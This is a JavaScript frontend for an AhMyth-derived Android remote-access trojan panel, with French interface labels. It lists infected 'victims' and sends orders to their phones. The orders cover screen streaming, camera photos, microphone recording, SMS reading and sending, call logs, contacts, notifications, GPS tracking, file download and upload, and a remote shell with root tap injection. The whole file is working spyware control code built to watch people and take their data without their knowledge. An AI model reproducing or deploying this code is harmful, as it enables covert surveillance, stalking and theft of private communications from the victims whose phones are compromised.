// ============================================================
//  AhMyth Web Lab — frontend (v2 protocol)
//  Talks to server.js over socket.io v2. Orders are sent as
//  plain payloads; the server encrypts them for the victim,
//  and decrypts victim responses before re-emitting them here.
// ============================================================
const $ = (s) => document.querySelector(s);
const socket = io('/', { query: { role: 'lab', token: new URLSearchParams(location.search).get('token') || 'ahmyth' } });

let victims = {};
let currentVictim = null;
let map = null, markers = {}, trackLine = null;

// ---------------- logging ----------------
function log(msg, level) {
    const el = $('#log');
    if (!el) return;
    const d = new Date().toLocaleTimeString();
    el.innerHTML += `<div class="${level || ''}">[${d}] ${msg}</div>`;
    el.scrollTop = el.scrollHeight;
}

// ---------------- order helpers ----------------
function sendOrder(extra, fields) {
    if (!currentVictim) return;
    const payload = Object.assign({ order: currentVictim.cmd, extra: extra || '' }, fields || {});
    socket.emit('order', { to: currentVictim.id, payload });
}

// ---------------- tabs / views ----------------
const TABS = [
    { id: 'screen',   label: '📺 Écran' },
    { id: 'camera',   label: '📷 Camera' },
    { id: 'files',    label: '📁 Fichiers' },
    { id: 'sms',      label: '💬 SMS' },
    { id: 'calls',    label: '📞 Appels' },
    { id: 'contacts', label: '👥 Contacts' },
    { id: 'mic',      label: '🎤 Micro' },
    { id: 'location', label: '📍 GPS + Track' },
    { id: 'wifi',     label: '📡 WiFi' },
    { id: 'notifs',   label: '🔔 Notifications' },
    { id: 'apps',     label: '📱 Apps' },
    { id: 'shell',    label: '💻 Shell' },
];

const CMD = {
    screen: 'x0000sc', camera: 'x0000ca', files: 'x0000fm', sms: 'x0000sm', calls: 'x0000cl',
    contacts: 'x0000cn', mic: 'x0000mc', location: 'x0000lm', wifi: 'x0000wf',
    notifs: 'x0000nt', apps: 'x0000ap', shell: 'x0000sh',
};

function buildTabs() {
    $('#tabs').innerHTML = TABS.map(t => `<div class="tab" data-tab="${t.id}">${t.label}</div>`).join('');
    $('#tabs').querySelectorAll('.tab').forEach(el =>
        el.onclick = () => showTab(el.dataset.tab));
}

function showTab(id) {
    currentVictim.cmd = CMD[id];
    document.querySelectorAll('.tab').forEach(t => t.classList.toggle('active', t.dataset.tab === id));
    document.querySelectorAll('.view').forEach(v => v.classList.toggle('hidden', v.id !== 'view-' + id));
    if (id === 'location') initMap();
    // auto-fetch on tab open
    const auto = { camera: () => sendOrder('camList'), files: () => sendOrder('ls', { path: '/storage/emulated/0/' }),
        sms: () => sendOrder('ls'), calls: () => sendOrder(''), contacts: () => sendOrder(''),
        wifi: () => sendOrder('ls'), notifs: () => sendOrder('ls'), apps: () => sendOrder('ls'),
        screen: () => sendOrder('status') };
    if (auto[id]) auto[id]();
}

// ---------------- victim list ----------------
function renderVictims() {
    const list = Object.values(victims);
    $('#sidebar').innerHTML = list.length === 0
        ? '<div class="victim muted">Aucune victime…</div>'
        : list.map(v => `
        <div class="victim ${currentVictim && currentVictim.id === v.id ? 'active' : ''}" data-id="${v.id}">
          <div class="model"><span class="dot ${v.connected ? 'on' : 'off'}"></span>${v.manf} ${v.model}</div>
          <div class="meta">Android ${v.release} · ${v.ip} · id ${v.id}</div>
        </div>`).join('');
    $('#sidebar').querySelectorAll('.victim[data-id]').forEach(el =>
        el.onclick = () => selectVictim(el.dataset.id));
}

function selectVictim(id) {
    currentVictim = Object.assign({ cmd: 'x0000ca' }, victims[id]);
    $('#noVictim').classList.add('hidden');
    $('#lab').classList.remove('hidden');
    renderVictims();
    buildViews();
    showTab('camera');
    log(`Lab ouvert sur ${currentVictim.manf} ${currentVictim.model} (${id})`, 'ok');
}

// ---------------- victim responses ----------------
const HANDLERS = {};

TABS.forEach(t => {
    socket.on(CMD[t.id], (data) => {
        log(`← ${CMD[t.id]} (${currentVictim ? currentVictim.id : '?'})`);
        if (HANDLERS[t.id]) HANDLERS[t.id](data);
    });
});

socket.on('victims', (list) => {
    victims = {};
    list.forEach(v => victims[v.id] = v);
    renderVictims();
    $('#connStatus').textContent = `${list.filter(v => v.connected).length} appareil(s) connecté(s)`;
});

socket.on('lab_log', (m) => log(m.msg, m.level));
socket.on('connect', () => $('#connStatus').textContent = 'connecté');
socket.on('auth_error', (e) => { $('#connStatus').textContent = '❌ ' + e; log('Auth refusée: ' + e, 'fail'); });
socket.on('disconnect', () => $('#connStatus').textContent = 'déconnecté');

// ---------------- view builders ----------------
function buildViews() {
    const vid = currentVictim.id;
    $('#views').innerHTML = `
    <div class="view hidden" id="view-screen"><div class="panel">
      <div class="row">
        <button onclick="startScreen()">▶️ Démarrer le stream</button>
        <button class="ghost" onclick="stopScreen()">⏹ Stop</button>
        <span id="screenStatus" class="muted"></span>
      </div>
      <p class="muted">⚠️ Le téléphone doit avoir accepté le dialogue "Partager l'écran" (au moins une fois, à l'ouverture de l'app). Le tap à distance nécessite le root (<code>input tap</code>).</p>
      <div style="position:relative; display:inline-block;">
        <img id="screenImg" style="max-width:100%; max-height:70vh; border-radius:8px; background:#000; display:block;" onclick="screenTap(event)">
      </div>
      <div class="row" style="margin-top:8px;">
        <button class="ghost" onclick="shellKey('HOME')">🏠 Accueil</button>
        <button class="ghost" onclick="shellKey('BACK')">◀️ Retour</button>
        <button class="ghost" onclick="shellKey('RECENTS')">🔲 Récents</button>
      </div>
    </div></div>

    <div class="view hidden" id="view-camera"><div class="panel">
      <div class="row">
        <button onclick="snap('snapBack')">📸 Photo arrière</button>
        <button onclick="snap('snapFront')">🤳 Photo avant</button>
        <button class="ghost" onclick="sendOrder('camList')">Liste caméras</button>
      </div>
      <div id="camList" class="muted"></div>
      <div id="camResult"></div>
    </div></div>

    <div class="view hidden" id="view-files"><div class="panel">
      <div class="row">
        <input id="fmPath" value="/storage/emulated/0/" style="flex:1">
        <button onclick="lsFiles()">Ouvrir</button>
      </div>
      <div class="row">
        <input type="file" id="upFile">
        <button onclick="uploadFile()">⬆️ Uploader vers le téléphone</button>
        <input id="upPath" placeholder="/storage/emulated/0/Download" value="/storage/emulated/0/Download">
      </div>
      <div id="upStatus" class="muted"></div>
      <table><thead><tr><th>Nom</th><th>Taille</th><th></th></tr></thead><tbody id="fmList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-sms"><div class="panel">
      <div class="row">
        <input id="smsTo" placeholder="Numéro" size="15">
        <input id="smsMsg" placeholder="Message" style="flex:1">
        <button onclick="sendSMS()">Envoyer SMS</button>
        <button class="ghost" onclick="sendOrder('ls')">Rafraîchir</button>
      </div>
      <div id="smsStatus" class="muted"></div>
      <table><thead><tr><th>Numéro</th><th>Message</th></tr></thead><tbody id="smsList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-calls"><div class="panel">
      <button class="ghost" onclick="sendOrder('')">Rafraîchir</button>
      <table><thead><tr><th>Numéro</th><th>Nom</th><th>Durée</th><th>Type</th></tr></thead><tbody id="callsList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-contacts"><div class="panel">
      <button class="ghost" onclick="sendOrder('')">Rafraîchir</button>
      <table><thead><tr><th>Nom</th><th>Numéro</th></tr></thead><tbody id="contactsList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-mic"><div class="panel">
      <div class="row">
        <input id="micSec" type="number" value="10" min="1" style="width:80px"> sec
        <button onclick="recordMic()">🎤 Enregistrer</button>
      </div>
      <div id="micResult"></div>
    </div></div>

    <div class="view hidden" id="view-location"><div class="panel">
      <div class="row">
        <button onclick="getLocation()">📍 Position unique</button>
        <button onclick="startTrack()">▶️ Track continu (30s)</button>
        <button class="ghost" onclick="sendOrder('stop',{order:'x0000lt'})">⏹ Stop track</button>
      </div>
      <div id="locStatus" class="muted"></div>
      <div id="mapid"></div>
    </div></div>

    <div class="view hidden" id="view-wifi"><div class="panel">
      <button class="ghost" onclick="sendOrder('ls')">📡 Scanner le WiFi</button>
      <table><thead><tr><th>SSID</th><th>BSSID</th><th>Signal</th><th>Sécurité</th></tr></thead><tbody id="wifiList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-notifs"><div class="panel">
      <button class="ghost" onclick="sendOrder('ls')">🔔 Récupérer notifications</button>
      <p class="muted">Nécessite l'accord "Accès aux notifications" une fois sur le téléphone.</p>
      <table><thead><tr><th>Heure</th><th>App</th><th>Titre</th><th>Texte</th></tr></thead><tbody id="ntList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-apps"><div class="panel">
      <button class="ghost" onclick="sendOrder('ls')">📱 Apps installées</button>
      <input id="appFilter" placeholder="filtrer…" oninput="filterApps(this.value)">
      <table><thead><tr><th>App</th><th>Package</th><th>Version</th><th>Type</th></tr></thead><tbody id="appList"></tbody></table>
    </div></div>

    <div class="view hidden" id="view-shell"><div class="panel">
      <div class="row">
        <input id="shellCmd" placeholder="ex: pm list packages -3, dumpsys battery, settings get global airplane_mode_on" style="flex:1"
               onkeydown="if(event.key==='Enter')runShell()">
        <button onclick="runShell()">Exécuter</button>
      </div>
      <p class="muted">Shell non-root (privilèges de l'app). Commandes utiles: <code>pm list packages</code>, <code>dumpsys battery</code>, <code>getprop</code>, <code>am start -a android.settings.SETTINGS</code></p>
      <div id="shellOut">—</div>
    </div></div>`;

    // wire handlers for this victim
    buildHandlers();
}

// ---------------- handlers per feature ----------------
let allApps = [];

function buildHandlers() {
    HANDLERS.screen = (d) => {
        if (d.screen) {
            const st = $('#screenStatus');
            if (!d.consent) st.textContent = '❌ accord "Partager l\'écran" pas encore donné sur le téléphone (ouvrir l\'app une fois)';
            else if (d.streaming) { st.textContent = '✅ streaming actif'; attachStream(); }
            else st.textContent = '⏸ en pause — clique "Démarrer le stream"';
        }
    };
    HANDLERS.camera = (d) => {
        if (d.camList) $('#camList').textContent = 'Caméras: ' + (d.list || []).map(c => c.name).join(', ');
        if (d.image && d.download) {
            $('#camResult').innerHTML = `<img class="snap" src="${d.download}"> <a href="${d.download}" download>Télécharger</a>`;
            log('📸 photo reçue', 'ok');
        }
    };
    HANDLERS.files = (d) => {
        if (d.file && d.download) { location.href = d.download; log('⬇️ ' + d.name + ' téléchargé', 'ok'); return; }
        if (d.uploaded !== undefined) {
            $('#upStatus').textContent = d.uploaded ? `✅ ${d.name} → ${d.path}` : `❌ échec: ${d.error}`;
            return;
        }
        if (Array.isArray(d)) {
            $('#fmList').innerHTML = d.map(f => `<tr><td>${f.isDir ? '📁' : '📄'} <a href="#" onclick="enterDir('${f.path}');return false">${f.name}</a></td><td></td><td>${f.isDir ? '' : `<button class="ghost" onclick="dlFile('${f.path}')">⬇️</button>`}</td></tr>`).join('');
            log('📁 dossier reçu (' + d.length + ' entrées)', 'ok');
        }
    };
    HANDLERS.sms = (d) => {
        if (d.smsList) {
            $('#smsList').innerHTML = d.smsList.slice(0, 300).map(s => `<tr><td>${s.phoneNo}</td><td>${(s.msg || '').slice(0, 120)}</td></tr>`).join('');
            log('💬 ' + d.smsList.length + ' SMS', 'ok');
        } else if (d.sent !== undefined) {
            $('#smsStatus').textContent = d.sent ? '✅ SMS envoyé' : '❌ échec';
        }
    };
    HANDLERS.calls = (d) => {
        if (d.callsList) {
            $('#callsList').innerHTML = d.callsList.slice(0, 300).map(c =>
                `<tr><td>${c.phoneNo}</td><td>${c.name || '?'}</td><td>${c.duration}</td><td>${c.type == 1 ? 'entrant' : 'sortant'}</td></tr>`).join('');
            log('📞 ' + d.callsList.length + ' appels', 'ok');
        }
    };
    HANDLERS.contacts = (d) => {
        if (d.contactsList) {
            $('#contactsList').innerHTML = d.contactsList.slice(0, 500).map(c => `<tr><td>${c.name}</td><td>${c.phoneNo}</td></tr>`).join('');
            log('👥 ' + d.contactsList.length + ' contacts', 'ok');
        }
    };
    HANDLERS.mic = (d) => {
        if (d.file && d.download) {
            $('#micResult').innerHTML = `<audio controls src="${d.download}"></audio> <a href="${d.download}" download>MP3</a>`;
            log('🎤 audio reçu', 'ok');
        }
    };
    HANDLERS.location = (d) => {
        if (d.track) { // tracking frame
            if (!d.enable) { $('#locStatus').textContent = 'GPS désactivé'; return; }
            addTrackPoint(d);
            $('#locStatus').textContent = `tracking… ${d.lat}, ${d.lng} (${d.tracking ? 'actif' : 'inactif'})`;
            return;
        }
        if (d.enable) { setMarker(d.lat, d.lng); $('#locStatus').textContent = `📍 ${d.lat}, ${d.lng}`; log('📍 position reçue', 'ok'); }
        else $('#locStatus').textContent = 'GPS désactivé sur victim';
    };
    HANDLERS.wifi = (d) => {
        if (d.wifiList) {
            $('#wifiList').innerHTML = (d.list || []).map(w => `<tr><td>${w.ssid || '(caché)'}</td><td>${w.bssid}</td><td>${w.level} dBm</td><td>${w.capabilities || 'ouverte'}</td></tr>`).join('');
            log('📡 ' + d.total + ' réseaux WiFi', 'ok');
        }
    };
    HANDLERS.notifs = (d) => {
        if (d.ntList) {
            $('#ntList').innerHTML = (d.list || []).slice(0, 200).map(n =>
                `<tr><td>${n.time}</td><td>${n.pkg}</td><td>${n.title}</td><td>${(n.text || '').slice(0, 100)}</td></tr>`).join('');
            log('🔔 ' + (d.list || []).length + ' notifications', 'ok');
        }
    };
    HANDLERS.apps = (d) => {
        if (d.appList) {
            allApps = d.list || [];
            renderApps(allApps);
            log('📱 ' + d.total + ' apps', 'ok');
        }
    };
    HANDLERS.shell = (d) => {
        $('#shellOut').textContent = (d.out || '') + (d.err ? '\n[stderr]\n' + d.err : '') + (d.ok ? '' : '\n[erreur] ' + d.err);
        log('💻 shell: code ' + d.code, d.ok ? 'ok' : 'fail');
    };
}

// ---------------- feature actions ----------------
function snap(extra) { sendOrder(extra); }
function lsFiles() { sendOrder('ls', { path: $('#fmPath').value }); }
function enterDir(p) { $('#fmPath').value = p.endsWith('/') ? p : p + '/'; lsFiles(); }
function dlFile(p) { sendOrder('dl', { path: p }); }
function sendSMS() { sendOrder('sendSMS', { to: $('#smsTo').value, sms: $('#smsMsg').value }); }
function recordMic() { sendOrder('', { sec: parseInt($('#micSec').value) || 10 }); }
function getLocation() { sendOrder('', { order: 'x0000lm' }); }
function startTrack() { sendOrder('start', { order: 'x0000lt', sec: 30 }); log('▶️ track GPS démarré (30s)'); }
function runShell() {
    const cmd = $('#shellCmd').value;
    if (!cmd) return;
    $('#shellOut').textContent = '…exécution…';
    socket.emit('order', { to: currentVictim.id, payload: { order: 'x0000sh', cmd } });
}
function filterApps(q) {
    renderApps(allApps.filter(a => (a.name + ' ' + a.pkg).toLowerCase().includes(q.toLowerCase())));
}
function renderApps(list) {
    $('#appList').innerHTML = list.slice(0, 400).map(a =>
        `<tr><td>${a.name}</td><td class="muted">${a.pkg}</td><td>${a.version}</td><td>${a.system ? 'système' : 'user'}</td></tr>`).join('');
}

function uploadFile() {
    const f = $('#upFile').files[0];
    if (!f) { $('#upStatus').textContent = 'choisis un fichier'; return; }
    const fd = new FormData();
    fd.append('file', f);
    fd.append('path', $('#upPath').value);
    $('#upStatus').textContent = 'envoi…';
    fetch(`/api/upload/${currentVictim.id}`, { method: 'POST', body: fd })
        .then(r => r.json())
        .then(j => $('#upStatus').textContent = j.ok ? `✅ envoyé: ${j.sent} → ${j.to}` : '❌ ' + (j.error || '?'))
        .catch(e => $('#upStatus').textContent = '❌ ' + e);
}

// ---------------- live screen (scrcpy-like) ----------------
let streamAttached = false;
function startScreen() { sendOrder('start'); $('#screenStatus').textContent = 'démarrage…'; }
function stopScreen() { sendOrder('stop'); streamDetach(); $('#screenStatus').textContent = '⏹ stoppé'; }
function streamDetach() {
    streamAttached = false;
    const img = $('#screenImg');
    if (img) img.src = '';
}
function attachStream() {
    if (streamAttached || !currentVictim) return;
    streamAttached = true;
    const img = $('#screenImg');
    const tok = new URLSearchParams(location.search).get('token') || 'ahmyth';
    // cache-buster so the browser doesn't reuse an old stream
    img.src = `/api/screen/${currentVictim.id}/stream?t=${Date.now()}&tok=${tok}`;
}

// remote tap: converts click position (relative to displayed image) to
// device pixels, then runs `input tap X Y` through the shell (needs root)
let screenResolution = null;
function screenTap(ev) {
    if (!screenResolution) {
        // ask device resolution once via shell, fallback 1080x2340
        socket.emit('order', { to: currentVictim.id, payload: { order: 'x0000sh', cmd: 'wm size' } });
        screenResolution = [1080, 2340];
    }
    const img = ev.target;
    const rect = img.getBoundingClientRect();
    const rx = (ev.clientX - rect.left) / rect.width;   // 0..1
    const ry = (ev.clientY - rect.top) / rect.height;   // 0..1
    const x = Math.round(rx * screenResolution[0]);
    const y = Math.round(ry * screenResolution[1]);
    socket.emit('order', { to: currentVictim.id, payload: { order: 'x0000sh', cmd: `su -c 'input tap ${x} ${y}' 2>/dev/null || input tap ${x} ${y}` } });
    log(`👆 tap simulé en (${x}, ${y})`);
}

function shellKey(key) {
    const map = { HOME: 'KEYCODE_HOME', BACK: 'KEYCODE_BACK', RECENTS: 'KEYCODE_APP_SWITCH' };
    socket.emit('order', { to: currentVictim.id, payload: { order: 'x0000sh', cmd: `su -c 'input keyevent ${map[key]}' 2>/dev/null || input keyevent ${map[key]}` } });
    log(`🔘 ${key}`);
}

// ---------------- map / track ----------------
function initMap() {
    if (map) { map.invalidateSize(); return; }
    map = L.map('mapid').setView([48.8566, 2.3522], 13);
    L.tileLayer('https://{s}.tile.openstreetmap.org/{z}/{x}/{y}.png', { attribution: '© OSM' }).addTo(map);
    // load existing track history
    fetch(`/api/track/${currentVictim.id}`).then(r => r.json()).then(pts => {
        pts.forEach(p => addTrackPoint({ lat: p.lat, lng: p.lng }, true));
    }).catch(() => {});
}

function setMarker(lat, lng) {
    if (!map) initMap();
    const pos = [lat, lng];
    markers.cur = markers.cur || L.marker(pos).addTo(map);
    markers.cur.setLatLng(pos);
    map.panTo(pos);
}

function addTrackPoint(d, silent) {
    if (!map) initMap();
    const pos = [d.lat, d.lng];
    trackLine = trackLine || L.polyline([], { color: '#58a6ff' }).addTo(map);
    trackLine.addLatLng(pos);
    setMarker(d.lat, d.lng);
    if (!silent) map.panTo(pos);
}